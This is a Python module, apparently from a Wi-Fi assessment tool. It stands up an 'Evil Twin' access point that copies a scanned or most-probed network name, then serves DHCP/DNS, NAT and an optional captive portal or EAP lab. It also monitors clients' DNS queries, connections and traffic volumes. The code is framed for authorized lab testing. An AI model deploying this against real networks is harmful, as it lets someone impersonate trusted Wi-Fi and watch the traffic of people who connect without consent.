"""Evil twin attack service functions."""

from __future__ import annotations

import json
import shutil
import subprocess
import time
from datetime import datetime
from pathlib import Path
from typing import Optional

from rich import box
from rich.console import Group
from rich.live import Live
from rich.panel import Panel
from rich.prompt import Prompt
from rich.markup import escape as escape_markup
from rich.table import Table

from adapters.system_tools import managed_name_from_monitor, terminate_process
from app.ui.theme import BORDER_STYLE
from app.services.runtime_helpers import selected_network_record
from app.services.system.adapter_roles import dedicated_ap_radio, resolve_ap_interface, role_exclude_ifaces
from app.services.attacks.eap_lab import (
    DEFAULT_EAP_IDENTITY,
    DEFAULT_EAP_PASSWORD,
    DEFAULT_EAP_SSID,
    build_eap_hostapd_conf,
    eap_methods_label,
    valid_eap_identity,
    valid_eap_password,
    write_eap_lab_material,
)
from app.services.attacks.evil_twin_lab import (
    build_dnsmasq_conf,
    build_hostapd_conf,
    coerce_hostapd_channel,
    evaluate_isolation_check,
    parse_dnsmasq_leases,
    probe_lease_reachability,
    valid_hostapd_channel,
)
from app.services.attacks.lab_portal import LabCaptivePortal, PORTAL_BIND_IP
from cleanup import LAN_CIDR, apply_evil_twin_nat, remove_evil_twin_nat
from wifi.probes import preferred_evil_twin_ssid, probe_stats_from_app


_MAX_SERVICE_RESTARTS = 5
_MAX_RESTART_DELAY = 30.0
_DNS_LOG_READ_LIMIT = 64 * 1024
_DNS_ROW_LIMIT = 25
_CONNTRACK_CACHE_SECONDS = 4.0


def _start_private_child(app, argv: list[str]) -> subprocess.Popen:
    """Start a long-lived child through the shared runner so cleanup can reap it."""
    proc = app.command_runner.popen(
        argv,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    if proc is None:
        raise RuntimeError(f"Could not start {argv[0]}")
    return proc


def _restart_private_child(app, previous: Optional[subprocess.Popen], argv: list[str]) -> subprocess.Popen:
    """Reap the crashed child before starting a replacement."""
    if previous is not None:
        try:
            terminate_process(previous, timeout=3)
        except (OSError, RuntimeError, subprocess.SubprocessError) as exc:
            app.logger.log_evil_twin(f"Could not reap {argv[0]}: {exc}", error=True)
    return _start_private_child(app, argv)


def _switch_ap_interface_to_managed(app, original_settings: dict, interface: str) -> str:
    """Switch an AP interface to managed and remember the previous mode for rollback."""
    if not app.wifi_adapter.is_monitor_mode(interface):
        return interface
    managed_name = managed_name_from_monitor(interface)
    restores = original_settings.setdefault("evil_twin_mode_restores", {})
    # Record both the restore target and the intended rollback before touching
    # the adapter, so a failure mid-switch still restores the radio.
    app.wifi_adapter.pending_restore.setdefault(interface, managed_name)
    restores.setdefault(managed_name, "monitor")
    switched = app.wifi_adapter.set_managed_mode(interface, restart_network_manager=False)
    if switched != managed_name:
        restores.pop(managed_name, None)
        restores[switched] = "monitor"
    return switched


def _restore_original_radio_mode(app, original_settings: dict) -> bool:
    """Restore the pre-attack radio mode when the AP never started."""
    restores = original_settings.pop("evil_twin_mode_restores", {})
    if not restores or original_settings.get("evil_twin_ap_started"):
        return False
    restored = False
    for interface, previous_mode in restores.items():
        try:
            if previous_mode == "monitor":
                restored_name = app.wifi_adapter.start_monitor_mode(interface)
                if getattr(app, "interface_name", None) == interface:
                    app.interface_name = restored_name
                if getattr(app, "ap_interface", None) == interface:
                    app.ap_interface = restored_name
                app.logger.log_evil_twin(f"Restored monitor mode on {interface}")
            else:
                app.wifi_adapter.set_managed_mode(interface, restart_network_manager=False)
            restored = True
        except (OSError, RuntimeError, subprocess.SubprocessError) as exc:
            app.logger.log_evil_twin(f"Could not restore radio mode on {interface}: {exc}", error=True)
            app.console.print(f"[warning]Could not restore radio mode on {interface}.[/]")
    return restored


def _read_new_dns_rows(app, path: Path, state: dict) -> None:
    """Append newly written dnsmasq query rows using a persistent file offset."""
    try:
        size = path.stat().st_size
    except OSError:
        return
    if size < state["offset"]:
        state["offset"] = 0
    if size == state["offset"]:
        return
    try:
        with path.open("r", errors="replace") as handle:
            handle.seek(state["offset"])
            chunk = handle.read(_DNS_LOG_READ_LIMIT)
            state["offset"] = handle.tell()
    except OSError:
        return
    if not chunk:
        return
    state["rows"].extend(app._evil_twin_parse_dnsmasq_query_lines(chunk.splitlines()))
    del state["rows"][:-_DNS_ROW_LIMIT]



def run_evil_twin_attack(app) -> None:
    """Run Evil Twin attack workflow."""
    run_evil_twin_attack_impl(app, mode="psk")


def run_eap_lab_ap(app) -> None:
    """Stand up a local WPA-EAP lab AP (hostapd eap_server, no RADIUS relay)."""
    run_evil_twin_attack_impl(app, mode="eap")


def run_evil_twin_attack_impl(app, mode: str = "psk") -> None:
    """Create a lab access point for authorized wireless assessment."""
    original_settings = {}
    log_dir: Optional[Path] = None
    eap_mode = mode == "eap"

    try:
        app.console.print("[bold blue]Saving original network settings...[/]")
        try:
            resolved = app._ensure_wireless_iface_exists(app.interface_name)
        except FileNotFoundError as exc:
            app.console.print(f"[bold red]{exc}[/]")
            return
        if resolved != app.interface_name:
            app.logger.log_evil_twin(
                f"Resolved interface {app.interface_name!r} -> {resolved!r} (stale or missing name)"
            )
            app.console.print(
                f"[yellow]Using interface [cyan]{resolved}[/] "
                f"([dim]{app.interface_name}[/] is not present).[/]"
            )
            app.interface_name = resolved

        dedicated = dedicated_ap_radio(app)
        ap_iface = resolve_ap_interface(app)
        if dedicated:
            try:
                ap_iface = app._ensure_wireless_iface_exists(ap_iface)
            except FileNotFoundError as exc:
                app.console.print(f"[warning]AP interface missing ({exc}); using capture radio.[/]")
                dedicated = False
                ap_iface = app.interface_name
                app.ap_interface = None
            else:
                app.ap_interface = ap_iface
                if app.wifi_adapter.is_monitor_mode(ap_iface):
                    app.console.print(
                        "[bold blue]AP radio is in monitor mode; switching it to managed for hostapd.[/]"
                    )
                    ap_iface = _switch_ap_interface_to_managed(app, original_settings, ap_iface)
                    app.ap_interface = ap_iface
                app.console.print(
                    f"[info]Dual radio:[/] capture [cyan]{app.interface_name}[/] unchanged; "
                    f"AP [cyan]{ap_iface}[/]"
                )
                app.logger.log_evil_twin(f"Dual radio AP={ap_iface} capture={app.interface_name}")

        original_settings["evil_twin_ap_iface"] = ap_iface
        original_settings["evil_twin_dedicated_ap"] = dedicated

        mon_iface = app.wifi_adapter.find_monitor_interface()
        if not dedicated and mon_iface == app.interface_name:
            app.console.print(
                "[bold blue]Switching to managed mode for Evil Twin AP (hostapd requires AP/managed).[/]"
            )
            app.logger.log_evil_twin("Switching monitor interface to managed for hostapd")
            app.interface_name = _switch_ap_interface_to_managed(app, original_settings, app.interface_name)
            ap_iface = app.interface_name
            original_settings["evil_twin_ap_iface"] = ap_iface

        try:
            original_settings["ip_forward"] = Path("/proc/sys/net/ipv4/ip_forward").read_text(encoding="utf-8").strip()
        except OSError:
            original_settings["ip_forward"] = None
        original_settings["evil_twin_uplink"] = app._default_ipv4_uplink_interface(exclude=role_exclude_ifaces(app))

        default_ssid = ""
        default_channel = "1"
        default_source = ""
        target_band = None
        record = selected_network_record(app)
        if record:
            _bssid, network = record
            default_ssid, default_source = preferred_evil_twin_ssid(
                selected_ssid=str(network.get("ssid") or ""),
                probe_stats=probe_stats_from_app(app),
            )
            default_channel = str(network["channel"])
            target_band = network.get("band") if isinstance(network, dict) else None
            app.console.print(f"\n[bold yellow]Selected network: {network['ssid']} (Channel: {default_channel})[/]")
        else:
            default_ssid, default_source = preferred_evil_twin_ssid(
                selected_ssid="",
                probe_stats=probe_stats_from_app(app),
            )

        if eap_mode:
            default_ssid = DEFAULT_EAP_SSID
            default_source = "eap_lab"
            app.console.print(
                "[info]EAP lab AP uses a local hostapd EAP server (PEAP/TTLS). "
                "It does not proxy or relay to an external RADIUS.[/]"
            )

        if default_source == "probe" and default_ssid:
            app.console.print(
                f"[info]No broadcast target SSID; defaulting Evil Twin SSID to most-probed name "
                f"[cyan]{default_ssid}[/]"
            )
        stats = probe_stats_from_app(app)
        if stats:
            preview = Table(
                show_header=True,
                header_style="bold magenta",
                box=box.MINIMAL,
                border_style=BORDER_STYLE,
                title="[bold blue]Probe SSIDs[/]",
            )
            preview.add_column("SSID", style="yellow")
            preview.add_column("Stations", style="green", justify="right")
            for stat in stats[:8]:
                preview.add_row(stat.ssid, str(stat.station_count))
            app.console.print(preview)

        ssid_prompt = "Enter SSID for the EAP lab AP" if eap_mode else "Enter SSID for the Evil Twin"
        ssid = Prompt.ask(ssid_prompt, default=default_ssid)
        if not ssid and default_ssid:
            ssid = default_ssid
            app.console.print(f"[bold cyan]Using default SSID: {ssid}[/]")
        if not _valid_hostapd_ssid(ssid):
            app.console.print("[bold red]Invalid SSID. Use 1-32 bytes without line breaks.[/]")
            return

        fallback_channel = coerce_hostapd_channel(default_channel, fallback=1, band=target_band)
        channel_input = Prompt.ask(
            "Enter channel (2.4 GHz 1-14, 5 GHz 32-177, 6 GHz 1-233 with band hint)",
            default=str(fallback_channel),
        )
        try:
            requested_channel = int(channel_input)
        except (TypeError, ValueError):
            requested_channel = None
        # 6 GHz numbers overlap the other bands; trust the scanned band hint,
        # otherwise treat >177 as 6 GHz and everything else as 2.4/5 GHz.
        requested_band = target_band or ("6GHz" if requested_channel and requested_channel > 177 else None)
        if requested_channel is None or not valid_hostapd_channel(requested_channel, requested_band):
            app.console.print(
                f"[bold yellow]Invalid channel, using channel {fallback_channel}[/]"
            )
            channel = fallback_channel
            ap_band = target_band
        else:
            channel = requested_channel
            ap_band = requested_band

        use_wpa2 = False
        wpa_passphrase = ""
        eap_identity = DEFAULT_EAP_IDENTITY
        eap_password = DEFAULT_EAP_PASSWORD
        if eap_mode:
            eap_identity = Prompt.ask("Lab EAP identity", default=DEFAULT_EAP_IDENTITY)
            if not valid_eap_identity(eap_identity):
                app.console.print("[bold red]Invalid EAP identity. Use 1-64 characters without quotes or line breaks.[/]")
                return
            eap_password = Prompt.ask("Lab EAP password")
            if not valid_eap_password(eap_password):
                app.console.print("[bold red]Invalid EAP password. Use 1-63 characters without quotes or line breaks.[/]")
                return
        else:
            use_wpa2 = Prompt.ask("Enable WPA2-PSK security? (y/n)", choices=["y", "n"]) == "y"
            if use_wpa2:
                wpa_passphrase = Prompt.ask("Enter WPA2 passphrase (8-63 characters)")
                if not _valid_wpa_passphrase(wpa_passphrase):
                    app.console.print("[bold red]Invalid WPA2 passphrase. Use 8-63 characters without line breaks.[/]")
                    return

        isolate_clients = (
            Prompt.ask("Enable client isolation (block STA-to-STA)? (y/n)", choices=["y", "n"], default="n") == "y"
        )
        enable_portal = (
            Prompt.ask(
                "Enable lab captive portal (HTTP + DNS sink, no password form)? (y/n)",
                choices=["y", "n"],
                default="n",
            )
            == "y"
        )

        uplink_precheck = original_settings.get("evil_twin_uplink")
        uplink_ok, uplink_reason = app._evil_twin_nonwifi_internet_uplink_ok(uplink_precheck)
        if not uplink_ok:
            if uplink_reason == "no_uplink":
                app.logger.log_evil_twin("Precheck: no uplink excluding AP iface")
            else:
                app.logger.log_evil_twin(f"Precheck: uplink {uplink_precheck!r} is wireless")
        elif uplink_precheck:
            app.console.print(
                f"[success]Non-Wi-Fi uplink OK:[/] [cyan]{uplink_precheck}[/] "
                "(clients can use NAT/DNS if routing stays up after services stop)."
            )

        app.logger.log_evil_twin(
            "Attack started",
            ssid=ssid,
            channel=channel,
            security="WPA2-EAP" if eap_mode else ("WPA2" if use_wpa2 else "Open"),
            isolation=isolate_clients,
            portal=enable_portal,
        )
        log_dir = app.logger.log_dir / "evil_twin"
        log_dir.mkdir(exist_ok=True)
        original_settings["evil_twin_isolate"] = isolate_clients
        original_settings["evil_twin_portal"] = enable_portal
        original_settings["evil_twin_eap"] = eap_mode

        if eap_mode:
            if not shutil.which("openssl"):
                app.console.print("[bold red]openssl is required to create the EAP lab certificate.[/]")
                return
            try:
                material = write_eap_lab_material(
                    log_dir / "eap",
                    identity=eap_identity,
                    password=eap_password,
                )
            except Exception as exc:
                app.console.print(f"[bold red]Could not create EAP lab material: {exc}[/]")
                app.logger.log_evil_twin(f"EAP lab material failed: {exc}", error=True)
                return
            original_settings["temporary_configs"] = [material.user_file,material.private_key]
            hostapd_conf = build_eap_hostapd_conf(
                ap_iface=ap_iface,
                ssid=ssid,
                channel=channel,
                eap_user_file=material.user_file,
                ca_cert=material.ca_cert,
                server_cert=material.server_cert,
                private_key=material.private_key,
                isolate_clients=isolate_clients,
            )
            app.console.print(
                f"[info]Lab EAP identity [cyan]{eap_identity}[/]. "
                "Test STAs must trust this AP's short-lived self-signed cert (or skip validation).[/]"
            )
        else:
            hostapd_conf = build_hostapd_conf(
                ap_iface=ap_iface,
                ssid=ssid,
                channel=channel,
                wpa_passphrase=wpa_passphrase if use_wpa2 else None,
                isolate_clients=isolate_clients,
                band=ap_band,
            )
        dnsmasq_conf = build_dnsmasq_conf(
            ap_iface=ap_iface,
            log_dir=log_dir,
            portal=enable_portal,
        )

        app.console.print("[bold blue]Preparing network environment...[/]")
        original_settings["network_changed"] = True
        app.console.print("[bold blue]Configuring network interface...[/]")
        app.logger.log_evil_twin("Configuring network interface")
        added = subprocess.run(
            ["ip", "addr", "add", "192.168.1.1/24", "dev", ap_iface],
            capture_output=True,
            timeout=10,
        )
        if added.returncode:
            raise RuntimeError("Unable to reserve a session address without replacing existing addresses")
        original_settings["session_address"] = True
        time.sleep(2)

        lab_portal = None
        portal_ready = False
        if enable_portal:
            portal_log = log_dir / "portal.jsonl"
            try:
                lab_portal = LabCaptivePortal(PORTAL_BIND_IP, portal_log)
                lab_portal.start()
                portal_ready = True
                original_settings["lab_portal"] = lab_portal
                app.logger.log_evil_twin(f"Lab captive portal listening on {PORTAL_BIND_IP}:80")
            except OSError as exc:
                lab_portal = None
                original_settings["lab_portal"] = None
                app.console.print(
                    f"[bold red]Could not bind lab captive portal on {PORTAL_BIND_IP}:80: {exc}[/]"
                )
                app.logger.log_evil_twin(f"Lab portal bind failed: {exc}", error=True)

        hostapd_path = log_dir / "hostapd.conf"
        dnsmasq_path = log_dir / "dnsmasq.conf"
        original_settings.setdefault("temporary_configs",[]).extend([hostapd_path, dnsmasq_path])
        with open(hostapd_path, "w") as f:
            f.write(hostapd_conf)
        hostapd_path.chmod(0o600)
        with open(dnsmasq_path, "w") as f:
            f.write(dnsmasq_conf)
        dnsmasq_path.chmod(0o600)

        app.console.print("[bold blue]Starting Evil Twin access point...[/]")
        app.logger.log_evil_twin("Starting access point")
        hostapd_proc = _start_private_child(app, ["hostapd", str(hostapd_path)])
        original_settings["hostapd_proc"] = hostapd_proc
        time.sleep(3)
        if hostapd_proc.poll() is not None:
            app.logger.log_evil_twin("Failed to start hostapd", error=True)
            raise Exception("Failed to start hostapd. Check your wireless adapter.")

        app.logger.log_evil_twin("Starting DHCP server")
        dnsmasq_proc = _start_private_child(app, ["dnsmasq", "-C", str(dnsmasq_path), "-d"])
        original_settings["dnsmasq_proc"] = dnsmasq_proc
        time.sleep(2)
        if dnsmasq_proc.poll() is not None:
            app.logger.log_evil_twin("Failed to start dnsmasq", error=True)
            raise Exception("Failed to start dnsmasq. Check configuration.")
        original_settings["evil_twin_ap_started"] = True

        forward_result = app.command_runner.run(
            ["sysctl", "-w", "net.ipv4.ip_forward=1"],
            capture_output=True,
            timeout=5,
        )
        if not forward_result.ok:
            detail = (forward_result.stderr or forward_result.stdout or "").strip()
            app.logger.log_evil_twin(f"Enabling IP forwarding failed: {detail}", error=True)
            raise RuntimeError(
                "Could not enable IPv4 forwarding "
                f"(sysctl net.ipv4.ip_forward=1 returned {forward_result.returncode})."
            )
        exclude = role_exclude_ifaces(app)
        wan_iface = original_settings.get("evil_twin_uplink")
        if not wan_iface or wan_iface in exclude:
            wan_iface = app._default_ipv4_uplink_interface(exclude=exclude)
        if wan_iface in exclude:
            wan_iface = None
        if wan_iface and not (Path("/sys/class/net") / wan_iface).is_dir():
            wan_iface = None

        evil_twin_lan = LAN_CIDR
        app.logger.log_evil_twin("Configuring scoped iptables chains for Evil Twin internet sharing")
        nat_installed = False
        portal_nat = enable_portal and portal_ready
        try:
            app._lab_nat_pending = True
            apply_evil_twin_nat(
                ap_iface=ap_iface,
                wan_iface=wan_iface,
                lan_cidr=evil_twin_lan,
                portal=portal_nat,
                isolate_clients=isolate_clients,
            )
            nat_installed = bool(wan_iface)
        except Exception as exc:
            app.logger.log_evil_twin(f"Scoped iptables NAT setup failed: {exc}", error=True)
            app.console.print(f"[bold red]Could not install scoped NAT rules: {exc}[/]")

        if portal_ready:
            app.console.print(
                f"[success]Lab captive portal[/] on [cyan]http://{PORTAL_BIND_IP}/[/] "
                f"(DNS sink + HTTP DNAT, hits → {log_dir / 'portal.jsonl'})"
            )
        if nat_installed and (not enable_portal or portal_ready):
            app.console.print(
                f"[success]Internet sharing on[/] — NAT [dim]{evil_twin_lan}[/] → [cyan]{wan_iface}[/] "
                f"(AP [cyan]{ap_iface}[/], scoped WIFIANGEL_ET chains)"
            )
            app.logger.log_evil_twin(
                f"NAT/forward: LAN {evil_twin_lan} via AP {ap_iface} masq out {wan_iface}"
            )
        elif enable_portal and not portal_ready:
            app.console.print(
                "[bold red]NAT success not reported: the captive portal listener is not running.[/]"
            )
        elif not wan_iface:
            app.console.print(
                "[warning]No WAN uplink detected — clients join the lab AP but may not reach the internet. "
                "Connect Ethernet (default route) or a second online interface.[/]"
            )
            app.logger.log_evil_twin("No WAN iface; NAT skipped (no global FORWARD ACCEPT)")

        if isolate_clients:
            app.console.print("[info]Client isolation on: hostapd ap_isolate=1 and FORWARD DROP on AP iface.[/]")
        if enable_portal and not lab_portal:
            app.console.print("[warning]Portal selected but HTTP listener is not running.[/]")

        try:
            acct = subprocess.run(
                ["sysctl", "-n", "net.netfilter.nf_conntrack_acct"],
                capture_output=True,
                text=True,
                timeout=3,
            )
            original_settings["nf_conntrack_acct"] = acct.stdout.strip() if acct.returncode == 0 else None
            acct_enable = subprocess.run(
                ["sysctl", "-w", "net.netfilter.nf_conntrack_acct=1"],
                capture_output=True,
                timeout=5,
            )
            if acct_enable.returncode != 0:
                app.logger.log_evil_twin("Could not enable conntrack accounting", error=True)
        except (OSError, subprocess.SubprocessError):
            original_settings["nf_conntrack_acct"] = None

        dnsmasq_log = log_dir / "dnsmasq.log"
        if not dnsmasq_log.exists():
            dnsmasq_log.touch()

        with Live(refresh_per_second=4) as live:
            start_time = time.time()
            clients_connected = {}
            tcp_connections: list[tuple[str, str, str]] = []
            tcp_poll = {"last": 0.0}
            restarts = {"count": 0, "delay": 2.0, "next": 0.0}
            dns_state = {"offset": 0, "rows": []}
            conntrack_cache = {"last": 0.0, "bytes": {}}
            isolation_check = evaluate_isolation_check([], {}, isolated=isolate_clients)
            cache_dir = log_dir / "local"
            cache_dir.mkdir(exist_ok=True)
            session_file = cache_dir / f"clients_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
            leases_file = log_dir / "dnsmasq.leases"
            try:
                leases_file.touch(exist_ok=True)
                leases_file.chmod(0o600)
            except Exception as exc:
                app.logger.log_evil_twin(f"Warning: Could not create dnsmasq.leases file: {str(exc)}")

            while True:
                status_table = Table(
                    show_header=True,
                    header_style="bold magenta",
                    box=box.MINIMAL,
                    border_style=BORDER_STYLE,
                    title="[bold blue]EAP lab AP[/]" if eap_mode else "[bold blue]Evil Twin Status[/]",
                )
                status_table.add_column("SSID", style="cyan")
                status_table.add_column("Channel", style="green")
                status_table.add_column("Security", style="yellow")
                status_table.add_column("AP Status", style="magenta")
                status_table.add_column("Running Time", style="cyan")
                elapsed = int(time.time() - start_time)
                time_str = f"{elapsed//3600:02d}:{(elapsed%3600)//60:02d}:{elapsed%60:02d}"
                if eap_mode:
                    security_str = f"{eap_methods_label()} {escape_markup(eap_password)}"
                else:
                    security_str = f"WPA2-PSK {escape_markup(wpa_passphrase)}" if use_wpa2 else "Open"
                ap_status = "[bold green]Active"
                now = time.time()
                crashed = hostapd_proc.poll() is not None or dnsmasq_proc.poll() is not None
                if crashed and restarts["count"] >= _MAX_SERVICE_RESTARTS:
                    # A broken configuration used to respawn every second until
                    # the operator noticed; stop and say why instead.
                    ap_status = "[bold red]Stopped"
                    app.logger.log_evil_twin(
                        "Service keeps crashing; restart limit reached", error=True
                    )
                    app.console.print(
                        "[bold red]hostapd/dnsmasq stopped repeatedly; giving up after "
                        f"{_MAX_SERVICE_RESTARTS} restarts. Check {log_dir}.[/]"
                    )
                    app._recovery_failed = True
                    break
                if crashed and now >= restarts["next"]:
                    restarts["count"] += 1
                    restarts["next"] = now + restarts["delay"]
                    restarts["delay"] = min(restarts["delay"] * 2, _MAX_RESTART_DELAY)
                    ap_status = "[bold red]Error"
                    app.logger.log_evil_twin(
                        f"Service crashed, restart {restarts['count']}/{_MAX_SERVICE_RESTARTS}"
                    )
                    if hostapd_proc.poll() is not None:
                        hostapd_proc = _restart_private_child(
                            app,
                            hostapd_proc,
                            ["hostapd", str(hostapd_path)],
                        )
                        original_settings["hostapd_proc"] = hostapd_proc
                    if dnsmasq_proc.poll() is not None:
                        dnsmasq_proc = _restart_private_child(
                            app,
                            dnsmasq_proc,
                            ["dnsmasq", "-C", str(dnsmasq_path), "-d"],
                        )
                        original_settings["dnsmasq_proc"] = dnsmasq_proc
                elif crashed:
                    ap_status = "[bold red]Waiting to restart"
                status_table.add_row(ssid, str(channel), security_str, ap_status, time_str)

                if now - tcp_poll["last"] >= 5.0:
                    tcp_poll["last"] = now
                    try:
                        tcp_connections = app._evil_twin_fetch_established_tcp_for_lan()
                    except Exception:
                        tcp_connections = []
                    if isolate_clients:
                        try:
                            lease_text = (
                                leases_file.read_text(encoding="utf-8", errors="replace")
                                if leases_file.exists()
                                else ""
                            )
                            parsed_leases = parse_dnsmasq_leases(lease_text)
                            ping_ok = probe_lease_reachability(
                                [item.ip for item in parsed_leases],
                                ap_iface,
                            )
                            isolation_check = evaluate_isolation_check(
                                parsed_leases,
                                ping_ok,
                                isolated=True,
                            )
                        except Exception:
                            pass

                tcp_table = Table(show_header=True, header_style="bold blue", box=box.MINIMAL, border_style=BORDER_STYLE, title="[bold blue]Active TCP ESTABLISHED Connections[/] (refresh ~5s, uses ss/netstat)")
                tcp_table.add_column("Local Address", style="cyan")
                tcp_table.add_column("Remote Address", style="green")
                tcp_table.add_column("State", style="yellow")
                for local, remote, state in tcp_connections:
                    tcp_table.add_row(local, remote, state)

                dns_table = Table(show_header=True, header_style="bold green", box=box.MINIMAL, border_style=BORDER_STYLE, title="[bold blue]Recent DNS Queries[/]")
                dns_table.add_column("Time", style="cyan")
                dns_table.add_column("Client IP", style="green")
                dns_table.add_column("Query", style="yellow")
                dns_table.add_column("Type", style="magenta")
                if dnsmasq_log.exists():
                    try:
                        _read_new_dns_rows(app, dnsmasq_log, dns_state)
                    except OSError:
                        pass
                for time_hint, client_ip, query_name, query_type in dns_state["rows"]:
                    dns_table.add_row(time_hint, client_ip, query_name, query_type)

                clients_table = Table(show_header=True, header_style="bold yellow", box=box.MINIMAL, border_style=BORDER_STYLE, title="[bold blue]Connected Clients[/]")
                clients_table.add_column("MAC Address", style="cyan")
                clients_table.add_column("IP Address", style="green")
                clients_table.add_column("Connected Since", style="yellow")
                clients_table.add_column("Data Transferred", style="magenta")
                try:
                    leases_file = log_dir / "dnsmasq.leases"
                    if leases_file.exists():
                        with open(leases_file, "r") as f:
                            leases = f.readlines()
                            current_clients = {}
                            for lease in leases:
                                parts = lease.split()
                                if len(parts) >= 5:
                                    mac = parts[1]
                                    ip = parts[2]
                                    hostname = parts[3]
                                    if ip.startswith("192.168.1."):
                                        prior = clients_connected.get(mac)
                                        if prior and prior.get("ip") == ip and prior.get("connected_since"):
                                            first_seen = prior["connected_since"]
                                        else:
                                            first_seen = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                                        current_clients[mac] = {"ip": ip, "hostname": hostname, "connected_since": first_seen}
                                        if mac not in clients_connected:
                                            app.logger.log_evil_twin(f"New client connected: {mac} ({ip})")
                            clients_connected = current_clients
                            try:
                                with open(session_file, "w") as f:
                                    json.dump(clients_connected, f)
                            except Exception:
                                pass
                except Exception:
                    pass

                now = time.time()
                if now - conntrack_cache["last"] >= _CONNTRACK_CACHE_SECONDS:
                    conntrack_cache["last"] = now
                    conntrack_cache["bytes"] = {
                        details["ip"]: app._evil_twin_nf_conntrack_bytes_for_ip(details["ip"])
                        for details in clients_connected.values()
                    }
                for mac, details in clients_connected.items():
                    b = conntrack_cache["bytes"].get(details["ip"], 0)
                    clients_table.add_row(
                        mac,
                        details["ip"],
                        details["connected_since"],
                        app._evil_twin_format_bytes(b),
                    )

                lab_table = Table(
                    show_header=True,
                    header_style="bold cyan",
                    box=box.MINIMAL,
                    border_style=BORDER_STYLE,
                    title="[bold blue]Lab portal / isolation[/]",
                )
                lab_table.add_column("Portal", style="cyan")
                lab_table.add_column("HTTP hits", style="green", justify="right")
                lab_table.add_column("Isolation", style="yellow")
                lab_table.add_column("Two-lease check", style="magenta")
                if lab_portal:
                    portal_state = "HTTP + DNS sink"
                    hit_count = str(lab_portal.hit_count)
                elif enable_portal:
                    portal_state = "failed"
                    hit_count = "0"
                else:
                    portal_state = "off"
                    hit_count = "0"
                iso_label = "on" if isolate_clients else "off"
                lab_table.add_row(
                    portal_state,
                    hit_count,
                    iso_label,
                    f"{isolation_check.status}: {isolation_check.detail}",
                )

                live.update(
                    Group(
                        status_table,
                        Panel(clients_table, border_style=BORDER_STYLE, box=box.MINIMAL),
                        Panel(lab_table, border_style=BORDER_STYLE, box=box.MINIMAL),
                        Panel(dns_table, border_style=BORDER_STYLE, box=box.MINIMAL),
                        Panel(tcp_table, border_style=BORDER_STYLE, box=box.MINIMAL),
                    )
                )
                time.sleep(1)
    except KeyboardInterrupt:
        app.logger.log_evil_twin("Attack stopped by user")
        label = "EAP lab AP" if eap_mode else "Evil Twin attack"
        app.console.print(f"\n[bold yellow]{label} stopped by user.[/]")
    except Exception as exc:
        app.logger.log_evil_twin(f"Error during attack: {str(exc)}", error=True)
        label = "EAP lab AP" if eap_mode else "Evil Twin attack"
        app.console.print(f"\n[bold red]Error during {label}: {str(exc)}[/]")
    finally:
        app.cleanup_evil_twin(original_settings, log_dir)
        app.current_menu = "attack"


def cleanup_evil_twin(app, original_settings, log_dir=None) -> None:
    """Cleanup Evil Twin attack resources."""
    failures = []

    def attempt(name, fn, *args, **kwargs):
        try:
            fn(*args, **kwargs)
            return True
        except (OSError, RuntimeError, ValueError, subprocess.SubprocessError) as exc:
            failures.append(name)
            app.logger.error("Recovery of %s failed: %s", name, exc)
            return False

    portal = original_settings.pop("lab_portal", None)
    if portal:
        attempt("portal", portal.stop)
    for key in ("hostapd_proc", "dnsmasq_proc"):
        proc = original_settings.pop(key, None)
        if proc:
            attempt(key, terminate_process, proc, timeout=3)
            if proc.poll() is None:
                failures.append(key)
    for path in original_settings.pop("temporary_configs", []):
        attempt("temporary configuration", path.unlink, missing_ok=True)
    if getattr(app, "_lab_nat_pending", False) and attempt("firewall", remove_evil_twin_nat):
        app._lab_nat_pending = False
    network_changed = original_settings.pop("network_changed", False)
    if network_changed:
        for key, setting in (
            ("ip_forward", "net.ipv4.ip_forward"),
            ("nf_conntrack_acct", "net.netfilter.nf_conntrack_acct"),
        ):
            value = original_settings.get(key)
            if value is not None:
                attempt(
                    key,
                    app.command_runner.run,
                    ["sysctl", f"{setting}={value}"],
                    capture_output=True,
                    timeout=5,
                    check=True,
                )
        iface = original_settings["evil_twin_ap_iface"]
        if original_settings.get("session_address"):
            attempt(
                "session address",
                app.command_runner.run,
                ["ip", "addr", "del", "192.168.1.1/24", "dev", iface],
                capture_output=True,
                timeout=5,
                check=True,
            )

    if not original_settings.get("evil_twin_ap_started"):
        if _restore_original_radio_mode(app, original_settings):
            original_settings["evil_twin_mode_restored"] = True

    if network_changed and not original_settings.get("evil_twin_mode_restored"):
        def verify():
            if app.wifi_adapter.get_interface_type(iface) != "managed":
                raise RuntimeError("Could not verify adapter recovery")

        attempt("adapter", verify)
    if failures:
        app._recovery_failed = True
        app.console.print("[error]Recovery incomplete · " + ", ".join(failures) + "[/]")


def _valid_hostapd_ssid(ssid: str) -> bool:
    if not ssid or "\n" in ssid or "\r" in ssid:
        return False
    return 1 <= len(ssid.encode("utf-8", errors="ignore")) <= 32


def _valid_wpa_passphrase(passphrase: str) -> bool:
    if not passphrase or "\n" in passphrase or "\r" in passphrase:
        return False
    return 8 <= len(passphrase) <= 63
